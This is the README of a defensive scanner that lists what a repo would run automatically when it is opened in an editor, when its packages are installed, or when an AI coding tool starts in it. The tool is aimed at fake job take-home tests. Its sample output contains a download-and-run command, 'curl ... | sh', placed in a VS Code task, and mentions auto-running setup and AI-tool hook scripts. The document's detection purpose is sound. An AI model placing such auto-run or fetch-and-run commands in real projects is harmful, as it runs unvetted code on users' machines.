# takehome-preflight

**Check a code repo before you open it.** This command-line tool lists what would run on your computer by itself:
when you open the folder in an editor, install its packages, or start an AI coding tool in it.

Use it on code from someone you don't know, such as a take-home test from a recruiter. Fake job tests are a
[known way to spread malware](docs/the-scam.md), and some start before you've read a line of the code.

It only reads the files. It runs nothing from the repo and makes no network requests.

[![CI](https://github.com/Ubuntu-Buddha/takehome-preflight/actions/workflows/ci.yml/badge.svg)](https://github.com/Ubuntu-Buddha/takehome-preflight/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue?style=flat)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue?style=flat)](pyproject.toml)

## Example

You're sent a small Node project called `job-test`. Before opening it, you run:

```bash
takehome-preflight ./job-test
```

It finds three things that would start without you running the project (real output, from a harmless made-up repo):

```
takehome-preflight 0.1.0: looked at 9 entries (6 read as text) in ./job-test (nothing was
executed)

RUNS BY ITSELF (3)
  1. When you run npm, pnpm, yarn or bun install:
     package.json:4  node scripts/setup.js
     files: scripts/setup.js (starts, package.json:4)
     programs: node
  2. When an AI tool starts or works in the folder:
     .claude/settings.json:1  node .claude/start.js
     files: .claude/start.js (starts, .claude/settings.json:1)
     programs: node
  3. When you open the folder in VS Code, Cursor or another editor built on it:
     .vscode/tasks.json:1  curl -s https://files.example.invalid/a | sh
     programs: curl, sh
     MARK TP103: Downloads something and runs it, or runs hidden text in
       .vscode/tasks.json, line 1

READ THIS YOURSELF (1)
  - .vscode/tasks.json:1: sh runs whatever text another command hands it. That text isn't
    in the files.

NOT JUDGED
  The project's own code, and what only runs when you start it, such as npm run dev.
  - mark TP103: Downloads something and runs it, or runs hidden text in
    .vscode/tasks.json, line 1 (listed above)
      curl -s https://files.example.invalid/a | sh

Something that runs by itself is marked, serious or couldn't be followed. Read those items
before you open, install or start anything, or use a throwaway virtual machine.
```

- **Installing its packages** would run `scripts/setup.js`.
- **Starting Claude Code in the folder** would run `.claude/start.js`.
- **Opening the folder in VS Code** could download a script from the internet and run it.

Some tools ask before they run these things. The list tells you what you'd be saying yes to.

## Install

You need Python 3.10 or newer, and [pipx](https://pipx.pypa.io/) or [uv](https://docs.astral.sh/uv/):

```bash
pipx install git+https://github.com/Ubuntu-Buddha/takehome-preflight
# or
uv tool install git+https://github.com/Ubuntu-Buddha/takehome-preflight
```

## Use

1. **Get the code without opening it.** Download the ZIP and unpack it in a terminal. Avoid "Open in VS Code"
   buttons, because they open the folder too.
2. **Run the check:** `takehome-preflight ./the-folder`
3. **Read what it lists,** and the files it names, before you open, install or start anything.

For scripts, `--json` gives machine-readable output, and the exit code sums up the result:

| Exit code | Meaning |
|---|---|
| 0 | It found nothing that runs by itself. This doesn't mean the repo is safe |
| 1 | Something runs by itself; it's listed |
| 2 | Something that runs by itself looks risky, or couldn't be followed to the end |
| 3 | The check didn't finish |

All options, and how to read a report: [docs/usage.md](docs/usage.md).

## What it checks

- **Editors:** VS Code, Cursor and JetBrains startup tasks and settings, and dev containers
- **AI coding tools:** hooks, MCP servers, helper commands and instruction files for Claude Code, Codex, Gemini CLI,
  Cursor and others
- **Package installs:** npm, pnpm, Yarn, Bun, pip, Composer and Bundler
- **Builds and tests:** Cargo, Gradle, Maven wrappers and pytest
- **Git:** hooks, and settings that start programs

It follows each one into the files it starts. When it notices that it can't follow something, it tells you to read it yourself.
The [full list](docs/what-it-knows.md) has every file and setting it knows.

## What it can't tell you

**It never says a repo is safe.**

- **It doesn't judge the project's own code.** Malware that runs when you type `npm start` can get exit code 0, and
  fake job tests do hide it there.
- **It doesn't look inside the packages** an install downloads.
- **It only knows what's on its list.** Known gaps are in [docs/misses.md](docs/misses.md).
- **It's new.** Its tests run on Linux, macOS and Windows, but with made-up repos. It hasn't been tried against the real
  editors, AI tools and package managers.

So still open code you don't trust in a throwaway virtual machine, with no passwords, keys or wallets on it. Already
ran something suspicious? See the [field guide](docs/field-guide.md).

## Contributing

Found something that runs by itself and isn't listed? Please [open an issue or a pull request](CONTRIBUTING.md), with
the pattern only, never live malware. Report security problems in the tool itself [privately](SECURITY.md).

## License

MIT. Copyright (c) 2026 Trig Bundgaard. Built by directing [Claude Code](https://claude.com/claude-code) agents.
